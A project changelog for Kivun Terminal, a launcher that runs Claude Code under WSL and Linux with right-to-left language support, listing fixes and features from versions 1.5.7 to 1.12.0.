# Changelog

All notable changes to Kivun Terminal are documented here.
Format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/).

## [1.12.0] - 2026-12-27

- The window asks two things, in the order a new user can answer them: **1 Choose your project folder** and
  **2 Choose how Claude works** (the model and the conversation). One line beside each title says why it is there.
- Profiles are called **saved projects**. **Save as a project...** stands beside Launch and offers the folder's name; a new
  user sees no list until the first one is saved. **Remove** takes a project off the list, and its folder and files stay.
  The profiles you saved are all there.
- The window is as tall as its content, and **Launch**, **Cancel** and an error message stay in view on a small screen and
  with **Advanced options** open. Its bottom no longer goes behind the taskbar.
- The window opens without waiting for Ubuntu. The sound settings are read when **Advanced options** opens.
- **Open config.txt** is at the end of **Advanced options**. The window's title is "Kivun Terminal".

## [1.11.0] - 2026-12-24

- Claude Code's colors fit the Kivun background: a light theme on a light background, a dark
  theme on a dark one, in Kivun sessions only. Your saved theme stays as it is, and `auto` and
  custom themes are kept. Yellow and grey text is readable on light and on dark backgrounds.
- The status line shows the exact day and hour of each limit reset beside the countdown, the
  tokens of the main conversation and of its helper agents, your Claude plan and the Claude
  Code version. The countdowns move every minute, also while Claude is idle.
- Quick options and typed flags reach Claude whole: a value in double quotes, such as
  `--append-system-prompt "answer in Hebrew, in short"`, stays in one piece from the folder
  picker, from the right-click menu and on Linux. An instruction from a quick option is added
  to the reply-language instruction, so Claude follows both.
- The folder picker has quick options for `Plan first`, `Auto`, `Extra high effort` and
  `Max effort`, and opens at its full size at 125% and 150% display scaling.
- A named profile keeps its folder when you launch another folder once. The `Save folder`
  button beside the path box changes it.
- The Windows installer adds an audio player (`paplay`) to Ubuntu, and the Linux installer adds
  one when none is there, so the voice alerts have a program to play them. On a computer that
  already has Kivun, run the installer again to get it.
- "Attention required" plays when Claude's last reply asks you something, or when a question box
  or a plan approval is on screen. Its repeat reminder follows the last reply.
- Your own recordings in `~/.claude/sounds` stay in place when Kivun starts or updates. Delete
  a recording and start Kivun again to get the bundled clip back (on Linux, run
  `linux/install.sh` again).
- The sound controls in the folder picker, and the `Sound ON`, `Sound OFF` and other files in
  `%LOCALAPPDATA%\Kivun-WSL\sounds`, act on the Ubuntu that Kivun uses, also when it is
  registered as `Ubuntu-24.04`.
- When `~/.claude/settings.json` contains a typo, Kivun leaves the file exactly as it is.
- Hebrew and Arabic replies start from the right and numbers stay in their place, also when
  Claude redraws the screen and when Kivun is started from a Windows Terminal tab. The status
  line and other left-to-right rows keep their colors beside right-to-left text.
- Konsole does not draw a colored bar at the left edge while Claude redraws the screen.
- On Linux, Claude uses the output style you chose in it, and `--continue` or `--resume` in a
  folder with no conversation opens a fresh session. Run `linux/install.sh` again to get both.
- `config.txt` lists the models, permission modes and effort levels Claude Code accepts, and
  says how to write a value with spaces. An existing `config.txt` is kept as it is.

## [1.10.1] - 2026-11-29

- Folders whose names contain parentheses or `&`, such as `New folder (2)` or `R&D`, open in
  Kivun Terminal from the right-click menu and from the folder picker.
- When Konsole is missing inside Ubuntu, the launcher installs it without asking for the Ubuntu
  password and opens Claude in Konsole as soon as the install finishes.
- Startup commands chosen in the folder picker are typed into the Konsole window of that launch,
  also when other Kivun Terminal windows are open.
- Each release appears on GitHub with the signed installer already attached, and its release
  notes list the SHA-256 of that installer.
- The offline installer, `offline-install.cmd`, runs all four steps. When the WSL runtime or
  Ubuntu install fails, it shows the error code and the log to read.

## [1.10.0] - 2026-09-03

### Added: Claude Code now stays on Anthropic's current release channel

Anthropic publishes Claude Code on two channels. `stable` is conservative and can sit on
the same build for weeks; `latest` is the current one. Whichever channel a machine installed
from is the one its built-in auto-updater follows from then on, so a Claude installed without
an explicit channel quietly falls behind while reporting itself up to date. Measured on
2026-09-03: `stable` was at 2.1.236 and `latest` at 2.1.258, twenty-two releases apart.

Kivun now puts Claude on `latest` everywhere it installs or repairs it:

- A fresh install inside WSL passes `latest` to Anthropic's installer, so the first build is
  the current one and the updater follows the current channel from then on.
- A machine that already had Claude before this version runs the new `kivun-fast-updates.sh`
  once, on the next launch. It writes one key, `"autoUpdatesChannel": "latest"`, into
  `~/.claude/settings.json` using python3 or node, whichever is present, through a temp
  file so a crash can never leave a truncated settings file. It runs offline, takes a
  moment, and always exits 0, so it can never block a launch. Only a machine with neither
  python3 nor node falls back to a detached `claude install latest`.
- The one-time updater repair migrates to `latest` instead of a bare `install`.
- The Linux installer does the same on both of its paths, and every "install it yourself"
  hint in the launcher now shows the `latest` form.

The new script is packaged by the Windows installer, CRLF-normalised like the other shipped
scripts, and removed on uninstall.

### Changed

- The picker screenshot in the READMEs was refreshed.
- The README language switcher now includes Hebrew and no longer lists one language twice.

## [1.9.0] - 2026-08-19

### Fixed — a project folder with Hebrew (or any non-English) letters in its path

Picking a folder whose path contained Hebrew silently launched Claude in the **home
directory** instead. The picker writes the chosen path to `kivun-workdir.txt` as UTF-8,
but `kivun-terminal.bat` never set a codepage, so cmd read that file with the OEM console
codepage (862 on a Hebrew Windows) and got mojibake. The mangled path failed the folder
check, `wslpath` converted the garbage, and the launcher's own "path unreachable" guard
fell back to `%USERPROFILE%` — from the user's side, "my project didn't open".

Fix: `chcp 65001` at the top of the launcher, ahead of every file read — the same line
ClaudeCode Launchpad CLI has always had. Measured before/after on a Hebrew-named folder:
before, `wslpath` returned `/mnt/c/.../<mojibake>` and `test -d` failed inside WSL; after,
the real folder is reachable. Same line added to `kivun-apply-color.cmd` (it wslpath-converts
its own install directory) and `kivun-diagnostics.cmd` (it reported the mangled path, hiding
the bug). Bonus: the launcher file is itself UTF-8 and contains Hebrew in the `CLAUDE_PROMPT`
line, which the OEM codepage was also corrupting on every launch.

### Fixed — a project folder path ending in a backslash

Picking a drive root (the browse dialog returns `Y:\`), or typing a path with a trailing
slash, sent the user to their home directory instead. Two separate faults, one cause:
`wslpath` returns `.` for a path ending in `\` (so the launcher's "unreachable path" guard
substituted `%USERPROFILE%`), and inside a quoted argument a trailing backslash **escapes
the closing quote**, mangling every argument after it. Measured: a child process received
1 argument instead of 3. The launcher already stripped the trailing slash off its own
install directory; now it does the same for the picked folder, and restores a bare drive
letter as `Y:\.` so it stays a real directory. Same fix in ClaudeCode Launchpad CLI, where
the mangled argument reached `wt.exe` and Windows Terminal reported the path as not found.

### Changed — an unreachable picked folder stops the launch instead of silently swapping it

When the folder the user picked could not be reached (most often a mapped network drive that
is not connected), the launcher quietly substituted `%USERPROFILE%` and started Claude there.
From the user's side that reads as "it ignored my choice", and worse, they start working in a
folder that is not their project. It now names the path, explains the likely cause, and stops
without starting Claude. The empty/`.` guards are untouched — in those cases the user never
chose a folder in the first place.

### Added — auto-continue "safe resume" (default on)

When the 5-hour limit resets, the watcher used to type a bare `continue` into the
session. It now (by default) types a short prompt that asks Claude to **run `git status`
and re-read the file it was mid-edit on first**, so a change that already landed before
the pause is reconciled instead of silently duplicated. Only Claude can reconcile — the
watcher just types — so the guard lives in the injected text. This guards the clean
limit-reset resume only; a hard crash mid-edit is Claude's own checkpointing. Turn it
off with `AUTO_CONTINUE_SAFE_RESUME=false` in `config.txt` for the old plain `continue`.
Mirrors the same change in the ClaudeCode Launchpad sibling. Config flows
`config.txt → kivun-launch.sh → KIVUN_AUTO_CONTINUE_SAFE_RESUME → wrapper`; new pure
helpers `resumeText()`/`boolOr()` with unit tests (17/17 pass).

## [1.8.0] - 2026-07-28

### Changed — the folder picker is now a signed program, not an HTA (fixes the Defender false alarm)

Windows Defender's machine-learning heuristic could flag the folder picker as
malware. The detection is on the *command line* pattern `mshta.exe <a local
.hta>` — a living-off-the-land technique — so it fires regardless of the file's
contents or our signature, and signing the launcher can't clear it (the process
Defender sees is Microsoft's own `mshta.exe`, and an `.hta` can't be signed).
This is the same fix already shipped in ClaudeCode Launchpad CLI v3.0.0.

v1.8.0 removes `mshta` entirely. The picker is now **KivunPicker.exe**, a small
signed native program that shows the *same* dialog by hosting the existing
picker UI inside the Microsoft Edge **WebView2** control. The UI (folder browse,
flags, profiles, colors, RTL languages, sounds, update check) is unchanged — it
is generated from the same source at build time — while the Windows operations
it needs (read/write files, browse for a folder, run a command) are handled by
the signed program instead of ActiveX/COM.

`kivun-terminal.bat` now launches `KivunPicker.exe` (a directly-invoked GUI exe
blocks the launcher until it closes, exactly like mshta did, so the folder is
read back the same way). Benefits: no `mshta` LOLBin pattern for Defender to
flag, and the picker process carries the publisher's Authenticode signature.

Notes:
- Requires the Microsoft Edge WebView2 Runtime (ships with Windows 11 and with
  Microsoft Edge); if missing, the picker shows a friendly message pointing to
  the free Microsoft download instead of failing silently.
- The legacy `folder-picker.hta` **and** the older `folder-picker.wsf` picker
  (also a LOLBin launch pattern, via `cscript`) are no longer installed, and any
  leftover copies are removed on upgrade. Kivun now ships no HTA/WSF launchers.
- `.NET Framework 4.8` (built into Windows 10 1903+/11) is the only runtime the
  program itself needs — nothing extra to download.

## [1.7.1] - 2026-07-18

### Changed — BiDi wrapper: default-mode test coverage (test/docs only, no runtime change)

Hardened the test suite so the automated checks cover the exact code path real
users run. No behavior changed and the Hebrew rendering was verified working.

- The richest fixtures (`core` / `extended` / `ltr-island`) were pinned to the
  legacy env combo and CI didn't run the shipping-default injector tests. Added
  `test/core-defaults.test.js`, `test/extended-defaults.test.js`,
  `test/ltr-island-defaults.test.js` (same inputs, shipping defaults
  `FLATTEN=on`/`BRACKET=off`), and added those plus the existing
  `flatten-colors-rtl` / `no-bracket-rtl-runs` / `cursor-forward-rtl` tests to
  the CI test list (both jobs in `build-linux.yml`). Expectations were derived
  from the injector's semantics and confirmed against actual output — no bug found.
- Added `test/known-limitations.test.js` to pin default-mode output for a few
  narrow edge inputs so any future change to them is caught in review.
- Added a "What the wrapper guarantees" section to `kivun-claude-bidi/README.md`
  (mixed-line ordering, no character substitution, streaming-safe chunking,
  input passthrough), with a pointer from the root README.

## [1.7.0] - 2026-07-12

### Added — optional auto-continue after the 5-hour limit resets (opt-in, default off)

When Claude Code hits the 5-hour usage cap, the session stays alive but idle
until you come back and type something. With the new **`AUTO_CONTINUE`** setting
turned on, Kivun notices the block, waits until the limit's real reset time has
passed, and then types `continue` once for you, so unattended work resumes on
its own.

This does **not** bypass the limit: it only waits for the reset the provider
itself reports (the statusline's `resets_at` epoch, else the time parsed from the
block message, else a conservative fixed wait) and then resumes. It is off by
default and conservative when on:

- **Capped** at `AUTO_CONTINUE_MAX` resumes per session (default 5), then it
  stops on its own.
- **Quiet hours** via `AUTO_CONTINUE_QUIET` (e.g. `23:00-07:00`): never types
  anything inside that local-time window; resumes once it ends if still blocked.
- **Fixed-wait fallback** `AUTO_CONTINUE_FALLBACK_MIN` (default 300 min) only
  when the exact reset time is unknown.
- **Disarms on any keystroke** while it is waiting — if you resume manually
  first, nothing is injected.

Implementation notes: the BiDi wrapper owns Claude's pty, so it can match the
verbatim block line (`Claude usage limit reached`) and write `continue` directly
— no keystroke simulation, works with the window minimized. The statusline now
also persists `{ five_hour: { pct, resets_at }, ts }` to
`~/.local/state/kivun-terminal/rate-limit.json` (atomic tmp+rename) so the
watcher knows the exact reset epoch. A new **`KIVUN_BIDI_PASSTHROUGH=1`** relay
mode lets an LTR user enable auto-continue (which forces the wrapper on) with
**no** BiDi transformation. Zero behavior change when the feature is off.

See `docs/RELEASE_NOTES_1.7.0.md` for the plain-language guide, caveats, and a
short note on provider terms of service.

## [1.6.3] - 2026-07-12

### Fixed — typing Hebrew in the Claude prompt no longer corrupts the line

Typing and editing Hebrew in the Claude prompt could paint a growing run of
spaces over the top banner, leave the cursor "one character off" from where you
were typing, and stop Backspace from visibly deleting. Root cause was confirmed
byte-for-byte from a live recording, not guessed: Claude's terminal redraws the
whole screen on every keystroke and navigates to the input box with a
cursor-forward move, and the BiDi wrapper mistook that navigation for real text
spacing — converting it into literal spaces and stamping a stray direction mark
at the wrong cell.

Two targeted fixes in the BiDi wrapper (`injector.js` v1.1.14 + v1.1.15): never
convert a cursor-forward move to spaces while it is line-start navigation, and
suppress the line-start direction mark when the redraw carries absolute or
vertical cursor motion (the screen-redraw signature). The input box is now a
byte-exact pass-through, so typing, Backspace and arrow-key editing behave
normally, while the BiDi fix for Hebrew *output* lines is untouched. Verified by
replaying the live recording through the fixed wrapper (space paints and stray
marks both drop to zero, output equals input for the whole session) with new
regression tests.

### Fixed — the keyboard toggle no longer goes "dead" right after a cold start

On a cold start the Alt+Shift language toggle could do nothing for up to about a
minute, then start working. The launcher's post-focus routine now keeps a
low-cost watch through Claude's startup and re-arms the keyboard layout only if
it was actually dropped while the app spun up, so Alt+Shift switches on the first
press. (The toggle stays **Alt+Shift**, matching Windows.)

### Changed — honest message when you change the terminal color

Changing the color in the picker's **Advanced options** now says the truth:
close all Kivun windows and reopen to see the new color. Konsole caches its color
scheme per process, so a new tab in the same window keeps the old color — the
1.6.2 "open a new tab to see it" wording could not deliver on Kivun. Your choice
is still saved immediately and applies to the next fresh window.

## [1.6.2] - 2026-07-12

### Improved — "Apply now" for terminal color, without a full relaunch

Changing the terminal color in the picker's **Advanced options** used to take
effect only on your next launch. Now the **Apply now** button regenerates
Konsole's color scheme immediately, so a **new tab** (Ctrl+Shift+T) shows the new
color right away — without relaunching Kivun and losing your running Claude
session. The already-open window keeps its color (Konsole can't repaint a live
session from a file edit), so the honest promise is "open a new tab to see it".

Under the hood a small helper pair (`kivun-apply-color.cmd` + `kivun-apply-color.sh`)
detects your real WSL distro and the WSLg user the same way the launcher does, so
the regenerated Konsole files land in the home you actually see. It's best-effort:
if WSL is unreachable the button still saves your choice and the next launch
applies it, exactly as before. (Recoloring the *already-open* window live would
need Konsole D-Bus, which is unreliable under WSLg; it stays on the roadmap until
it can be tested on a real machine.)

## [1.6.1] - 2026-07-06

### Fixed — the window no longer flakes on a cold start

On a cold or long-idle WSLg, the terminal window could open and then close again
within ~30 seconds on the first few launches, then finally stay open after a few
tries (confirmed from a field log). Two changes make the launcher ride out that
cold start instead of you retrying by hand:

- A short **display-readiness wait** before Konsole opens, so it isn't launched
  into a half-initialized WSLg display (bounded, ~6s max, and only when a probe
  tool is present — a healthy launch is never delayed).
- An **auto-retry**: since v1.6.0 a healthy Kivun window never closes on its own
  (it drops to a shell when Claude ends), so a window that dies within 45 seconds
  is a cold-start flake — the launcher now relaunches automatically, up to 3
  times, instead of leaving you to retry.

### Added — terminal color and a WSL memory cap in the folder picker

The picker's **Advanced options** now include:

- **Terminal color** — pick `kivun` / `dark` / `black` / `white` / keep Konsole's
  default, or type a custom hex, instead of hand-editing `config.txt`. Konsole
  repaints on a new window, so the color applies the next time you launch.
- **WSL memory limit** — cap how much RAM the WSL2 Linux VM may use, written to
  your `.wslconfig` (other keys preserved). It takes effect after WSL fully
  restarts; Kivun never restarts WSL for you.

## [1.6.0] - 2026-07-06

### Added — choose your terminal background color

`TERMINAL_COLOR` in `config.txt` now controls the Kivun window's background:

- Named themes: `kivun` (the light blue), `dark`, `black`, `white`, and `default`
  (keep Konsole's own default look, don't apply a custom scheme).
- Any custom color as a hex code, e.g. `TERMINAL_COLOR=#1e1e2e`.
- The **text color is chosen automatically** by luminance — dark text on a light
  background, light text on a dark one — so every color stays readable.

The color is written into the Konsole color scheme the launcher generates. A change
takes effect on the next launch; close all open Kivun windows first so Konsole
picks up the new scheme.

### Added — type `exit` to run commands, then `claude` to come back

When Claude ends, the Kivun window no longer closes. It drops to an interactive
shell (bilingual hint), so you can run an update, a `git` command, anything — then
type **`claude`** to return to Claude with the SAME BiDi wrapper, settings and
language, or **`exit`** to close the window. Applies to both the Konsole launcher
and the direct fallback.

## [1.5.18] - 2026-06-30

### Fixed — Alt+Shift now switches on the FIRST press (no startup dead zone)

On a freshly opened window you sometimes had to press Alt+Shift a few times before Hebrew/English
switched — then it worked. The launch log pinned the cause exactly: the keyboard layout is applied
before the window exists, WSLg **drops it when the new window grabs focus**, and the re-apply that
restores it **slept 2 seconds before its first attempt**. That left a ~2‑second window, right when
the terminal first appears and accepts typing, in which Alt+Shift did nothing. Whether you noticed
depended only on how fast you reached for the key — which is why it felt random.

- **The layout is now re‑armed the instant the window is focusable**, with no leading wait, so your
  very first Alt+Shift switches. Confirmed live on a clean cold start (`wsl --shutdown` baseline).
- **It re‑applies only when the layout was actually dropped.** Re‑applying resets the active group
  to the first language (English); doing that while you type would yank you back to English. So once
  the full cycle is loaded, Kivun stops touching it and leaves your chosen language alone.
- **It still survives a late cold‑start drop.** It keeps watch briefly and re‑arms if WSLg drops the
  layout again while Claude's TUI is still spinning up, then stops once the full cycle (correct order
  and count) has stayed loaded — so a multi‑language cycle is never falsely declared ready.

This builds on the v1.5.17 multi‑language fix; both the language *list* and the startup *timing* are
now correct. The native‑Linux launcher is unaffected.

## [1.5.17] - 2026-06-30

### Added — Alt+Shift now cycles ALL your Windows keyboard languages, in Windows order

If Windows had more keyboard languages than the terminal (e.g. English + Hebrew + English‑UK,
but the terminal only knew English + Hebrew), the two Alt+Shift cycles drifted out of step — so
the Windows tray could say "Hebrew" while the terminal still typed English, and you had to press
Alt+Shift several times before it landed right. **This is a bug, not user error.**

- **Kivun now reads your full Windows input‑language list (in Windows' own order) and loads the
  matching Linux layouts**, so one Alt+Shift inside Kivun steps through your languages exactly like
  Windows. English + Hebrew + English‑UK becomes a real 3‑step cycle (`us, il, gb`) that stays in
  lockstep with the Windows tray. Nothing to configure — it reads the list automatically.
- **Fully general, not Hebrew‑specific:** any languages (Arabic, Russian, French, Hindi, Greek…),
  via a comprehensive Windows→Linux language map. Each layout is verified to exist before use, so
  an unmappable language is skipped rather than breaking the keyboard.
- **English is always kept** (so you can always type commands/paths), and so is your configured
  `PRIMARY_LANGUAGE` — even when the cap below applies.
- **Linux cycles at most 4 layouts at once** (an XKB limit). With 5+ Windows languages, Kivun keeps
  the 4 most relevant (English + your language first) and notes the rest in the launch log.
- **Safe by design:** reads the registry with a hard‑kill timeout so a wedged WSL can't hang the
  launch; logging never corrupts the detected list; and `KIVUN_KBD_MATCH_WINDOWS=off` instantly
  restores the classic English + `PRIMARY_LANGUAGE` pair. The native‑Linux launcher is unchanged
  (no Windows registry there).

Designed and hardened via a multi‑agent adversarial review (7 blockers + 12 majors caught and
fixed before shipping) and validated by executing the detection logic against real and simulated
multi‑language setups.

## [1.5.16] - 2026-06-30

### Fixed — installer version, picker update button, and reopening a minimized window

Three fixes confirmed from a real failing machine's logs (see the field-test notes for v1.5.15):

- **Installer showed the wrong version.** The installer title, welcome page, and the Windows
  "Uninstall" entry were frozen at **v1.4.25** because the installer hardcoded its version and
  never read the `VERSION` file. It is now **stamped from `VERSION` at build time** (and the
  local-build fallback is bumped by `tools/bump-version.sh`), so it can never drift again.
- **Picker "Update available" button did nothing.** The folder picker built the correct latest
  release link but opened it with a call that can't open a URL, so clicking it silently failed.
  It now opens the release page via `ShellExecute` (your default browser).
- **Reopening Kivun could show nothing.** When a Kivun window was already open, reopening reused
  it but only *activated* it — which does **not** un-minimize a minimized window, so the new tab
  landed in a hidden window. Reopen now runs the same un-hide + map + raise sequence as a fresh
  launch, so the window comes back to the front.

**About the keyboard:** the field test confirmed v1.5.15's Alt+Shift switching is correct — on a
clean cold start the other PC switched Hebrew/English with no manual step. The failures traced to
a WSLg "wedge" (the window stuck minimized in a state only `wsl --shutdown` clears), which also
dragged the keyboard down. A true wedge cannot be recovered from inside Linux (every X call
reports success yet the window stays hidden); the cure remains the one-click **Repair Kivun
Display**. An automatic "looks wedged → offer Repair" prompt is the next change, landing with its
own launcher test.

## [1.5.15] - 2026-06-30

### Fixed — Hebrew/English Alt+Shift switching (XWayland restored; v1.5.14 was wrong)

**v1.5.14 was a mistake — this corrects it.** v1.5.14 switched the terminal to plain WSLg
(Wayland) believing that fixed the keyboard. It didn't: a clean-state test proved plain
Wayland shows the window but **Alt+Shift does not switch at all** (WSLg can't do live layout
switching on Wayland). The earlier "it works" check was running on leftover keyboard state,
which fooled it.

- **XWayland is the default again** (`KIVUN_FORCE_XCB=auto`). That is what actually switches
  Hebrew/English (via `setxkbmap` inside the X11 terminal) **and** what keeps the window
  visible (so the "only in the taskbar" bug stays fixed). One default, both problems solved.
  Verified from a fully clean state (reset WSLg + every window closed).
- Works for whatever RTL language you set in config — Hebrew, Arabic, Persian, and 20+ more —
  English paired with that language, toggled by Alt+Shift.
- `off` still forces plain Wayland for anyone who wants it (but it will not switch layouts).

If you installed v1.5.14, install v1.5.15 — it restores working Alt+Shift.

## [1.5.14] - 2026-06-30

### Fixed — Hebrew/English Alt+Shift switching works again (back to the v1.4 display mode)

The keyboard switching that worked through the last v1.4 broke in v1.5.9. Live testing pinned
the cause precisely: v1.5.9 **forced** the terminal onto a different display mode (XWayland/xcb)
to fix a separate "window only in the taskbar" bug — and that forced switch is what stopped
Alt+Shift from working. As an XWayland client, the terminal's keyboard ended up fighting
Windows' own Alt+Shift.

- **Plain WSLg is the default display mode again.** Confirmed live on a real machine: on plain
  WSLg the window opens visibly **and** Alt+Shift switches Hebrew/English — both, at once. So the
  XWayland switch was the regression, not the fix.
- **XWayland is now opt-in** (`KIVUN_FORCE_XCB=on` in `config.txt`), only for the rare machine
  whose window opens minimized and needs it. The default no longer touches the keyboard.
- No window regression: the WSLg graphics repair the installer already runs keeps the window
  visible on plain WSLg.

If switching misbehaved for you on a v1.5.9–v1.5.13 build, this is the fix — install v1.5.14.

## [1.5.13] - 2026-06-29

### Fixed — Hebrew/English switching now works on the FIRST launch

v1.5.12 added the missing keyboard tool (`setxkbmap`), but live testing on the same PC
caught a second layer: the layout was being applied **too early** — before the terminal
window had focus and while Claude was still starting up — so Windows' graphics bridge
dropped it and the first Alt+Shift did nothing. (Re-applying it by hand against the open
window worked, which pinpointed the cause as timing, not the mechanism.)

- The launcher now **re-applies the layout a few seconds after the window is up and
  focused** (in the background, so nothing is slowed down) and stops as soon as switching
  works — so Alt+Shift switches Hebrew/English from the first launch, with no manual step.

### Added — pick a different switch key if Alt+Shift clashes with Windows

Alt+Shift is also Windows' own "change input language" shortcut, so on some PCs Windows
grabs it first. You can now choose a different key in `config.txt`:

- **`KIVUN_KBD_TOGGLE`** (default `grp:alt_shift_toggle`). For a non-colliding key, set
  `grp:caps_toggle` (Caps Lock), `grp:win_space_toggle` (Win+Space), or `grp:rctrl_toggle`
  (Right Ctrl). The default is unchanged, so existing setups behave exactly as before.

## [1.5.12] - 2026-06-29

### Fixed — Hebrew/English Alt+Shift switching works again

Live testing on the failing PC (thank you!) caught a regression introduced by the
XWayland (xcb) switch back in v1.5.9: **the Alt+Shift toggle between Hebrew and English
stopped switching.** Under the old path, Windows/WSLg handled keyboard switching; making
Konsole an X11 client means the switch is now driven by `setxkbmap` *inside* Ubuntu — and
that tool wasn't being installed, so the toggle silently did nothing.

- The installer now installs **`x11-xkb-utils`** (which provides `setxkbmap`) in step
  `[4/7]`, alongside the other X tools. **Re-running the installer fixes an existing
  install** — the package step runs again on upgrade.
- The launcher no longer fails silently when `setxkbmap` is missing: it writes a clear
  warning to the launch log, so Diagnostics surfaces it instead of leaving you guessing.

This was invisible on a healthy WSLg (where the tool happens to already be present); it
only showed on the minimal Store Ubuntu that ships no X keyboard utilities until we add
them. The fix was verified live on the affected machine.

## [1.5.11] - 2026-06-29

### Changed — the installer now untangles WSL graphics for you (no commands)

v1.5.10 is verified working: once WSLg (the Linux-graphics bridge) is healthy, the
window opens and stays. The remaining issue was that a *wedged* WSLg paints no window
at all, and the cure — `wsl --shutdown` — was a command we asked the user to type.
**It no longer is.** At the end of setup the installer now does it automatically:

- runs **`wsl --update`** (best-effort, time-bounded) so a newer bridge is less likely
  to wedge, then **`wsl --shutdown`** so the first launch starts on a clean bridge.
  Both are safe at install time (WSL was just set up) and can never hang the installer.

For the rare case the window goes blank again later, there's now a one-click
**"Repair Kivun Display"** in the Start menu (it restarts WSL graphics) — so you fix it
with a click, never a typed command. The first launch can take ~10–15 seconds to paint
(it spins up the BiDi wrapper and Claude first); the launcher now waits up to ~15s and
finds the window by its process id so it doesn't give up early.

## [1.5.10] - 2026-06-29

### Fixed — the Konsole window now stays put (it was forking itself away)

Live testing on the failing PC (thank you!) isolated the real residual cause: **Konsole
forks by default**, so on WSLg the process Kivun launched handed the window off to a
second, daemon-owned instance — the window Kivun found, sized and raised at launch was
destroyed moments later and replaced by an **unmanaged** one that came up minimized and
was never presented. (v1.5.9's XWayland fix was correct and is kept — it's what let us
find/size/raise the window in the first place.)

- Kivun now launches Konsole with **`--nofork --separate`** (both probed for support),
  so the real window stays owned by the launched process and the size/raise/activate
  sticks to the window you actually get.
- It also **re-finds the surviving window by its process id** (with a short retry),
  not just by window class — immune to the fork hand-off.

### Note — if the window still doesn't appear: restart the graphics bridge

Separately, WSLg itself can get "wedged" and stop painting *any* Linux window (proven
with a trivial `xeyes` test). The cure is a one-time **`wsl --shutdown`** from a Windows
terminal, then relaunch. Kivun does **not** run this for you (it would close your other
WSL work). `TROUBLESHOOTING.md` now lists this as the first thing to try, and notes that
pre-release Ubuntu images (25.10 "resolute" / 26.04) with very new Konsole/Qt6 hit this
more often than stable Ubuntu 24.04 LTS.

## [1.5.9] - 2026-06-29

### Fixed — the real cause of "only in the taskbar, no window opens"

Diagnosed on an actual failing PC: Konsole was running as a **Qt6 Wayland** app
under WSLg, and `xdotool`/`wmctrl` (X11 tools) **cannot see a native-Wayland
window**. Every run logged *"Could not find Konsole window with xdotool"*, so all
the window-placement and visibility code (including v1.5.8's force-visible step,
which only runs once the window is found) **never executed** — the window came up
hidden/minimized.

- The launcher now **forces Konsole onto Xwayland** (`QT_QPA_PLATFORM=xcb`, probed
  first so a missing plugin can never break startup). Konsole then behaves as an
  ordinary X11 window that the existing tooling can **find, place, un-minimize,
  raise, name, set the icon on, and switch keyboard layouts in** — so the window
  actually appears. (This also explains why several smaller things were degraded
  under Wayland.)
- **Escape hatch:** a new `KIVUN_FORCE_XCB` setting in `config.txt` (`auto` default
  / `on` / `off`). If XWayland ever made Hebrew/RTL text or font sharpness look
  worse on a given machine, set `KIVUN_FORCE_XCB=off` to keep the Wayland backend.

### Added — every hard error now hands you a 1-click report

So users can send real data instead of just describing symptoms: on any hard error the
launcher now prints a short, plain-language message and — in a visible console —
**opens Kivun Diagnostics for you automatically**. Diagnostics saves
`Kivun-Report.txt` to your Desktop, opens it, **and pops open a folder with the file
highlighted** so you can just **drag it** into an email (`noambbb@gmail.com`) or a
[GitHub issue](https://github.com/noambrand/kivun-terminal-wsl/issues). The README
(English + Hebrew) now explains this prominently in plain, non-technical steps.

### Fixed — `wmic` purged everywhere (Windows 11 24H2 removed it)

`wmic` is gone on Windows 11 build 26200+, where it broke not just Diagnostics but
also the launcher's monitor detection (the window size was read via
`wmic DESKTOPMONITOR`, which returned nothing). Both the launcher
(`kivun-terminal.bat`) and the offline installer no longer call `wmic` at all —
monitor sizing falls back to the WSL-side detection (xrandr/Xinerama, reliable once
Konsole is on Xwayland). A CI guard now fails the build if any real `wmic`
invocation reappears in the shipped scripts.

### Fixed — "Kivun Diagnostics" produced no file

Also from the live PC: `wmic` was **removed from Windows 11 build 26200+**, and the
old report died at the `wmic` virtualization section before it ever saved the file
or opened it — so running Diagnostics produced nothing. Rewritten to:

- **Never use `wmic`.**
- Write the local sections (versions + the launch/Konsole/install logs) **first**,
  then **deliver the report — copy to your real Desktop and open it in Notepad —
  before** any slow WSL probe. You always get a readable report now.
- **Include `LAUNCH_LOG.txt` and `BASH_LAUNCH_LOG.txt`**, which carry the
  window-launch evidence (the old report never did).
- Keep the OneDrive-aware Desktop resolution from v1.5.8.

## [1.5.8] - 2026-06-29

### Fixed — window opened minimized/hidden and wouldn't show

On some PCs Kivun appeared only in the taskbar and the blue window never became
visible (it came up minimized/hidden and wouldn't restore on click). The launcher
now, after creating the Konsole window, **forces it to a visible foreground state**
— un-minimize, map, raise and activate (with `--sync`) — and, when no monitor size
is detected, places it at a guaranteed on-screen spot instead of trusting WSLg's
default placement. It also matches the window by the `kivun-terminal` class first.

### Fixed — never create a duplicate Ubuntu; reuse the one you have

If your PC already had Ubuntu registered under a different name (the Microsoft Store
often installs **`Ubuntu-24.04`**), Kivun looked only for a distro named exactly
`Ubuntu` — so it could set up a **second, empty `Ubuntu`** and run against the wrong
one. Kivun now **detects and reuses any existing Ubuntu** (prefers an exact `Ubuntu`,
otherwise the first `Ubuntu-*`), in **both the installer and the launcher**, via a
small shared picker (`kivun-detect-distro.cmd`). A brand-new machine with no Ubuntu
still gets a clean `Ubuntu` install — but an existing one is never duplicated.

### Fixed — "Kivun Diagnostics" now actually lands on your Desktop

The report is saved as `Kivun-Report.txt`, but it was copied to the literal
`%USERPROFILE%\Desktop` — which is the wrong place on the many PCs whose Desktop is
redirected to **OneDrive**, so nothing appeared. It now resolves your **real**
Desktop (OneDrive-aware) and copies there (and to the classic path as a fallback),
and prints the full path it used.

## [1.5.7] - 2026-06-29

### Fixed — installer no longer freezes when WSL was installed but Windows wasn't restarted

If a first run installed WSL (which **requires a restart**) and the user re-ran the installer
**before** restarting, the installer could **hang** — every `wsl` call sat waiting for a Linux
engine that can't start until the reboot, so the window looked frozen.

- **Detect-and-notify, never stall.** The installer now records when *it* installed WSL, and on
  the next run checks that marker **before** any `wsl` probe. If WSL still isn't responding, it
  **aborts cleanly with a clear, attention-getting notice** that explains *why* the restart is
  needed (Windows turned on its Linux engine; it only activates after a reboot) and exactly what
  to do. It does **not** restart the PC or do it for the user — it only notifies. The marker is
  set only when we installed WSL, so this is never a false alarm, and it clears itself once WSL
  is confirmed working.
- **Time limits on every quick WSL probe** (`wsl --status`, `wsl --version`, `wsl -d Ubuntu echo`,
  the Ubuntu-ready check) so a stuck `wsl.exe` can never freeze the installer — a timeout is
  treated as "not ready" and surfaces the restart / run-as-admin guidance instead of hanging.
  The long package/Claude install steps keep no time limit (they legitimately take minutes).
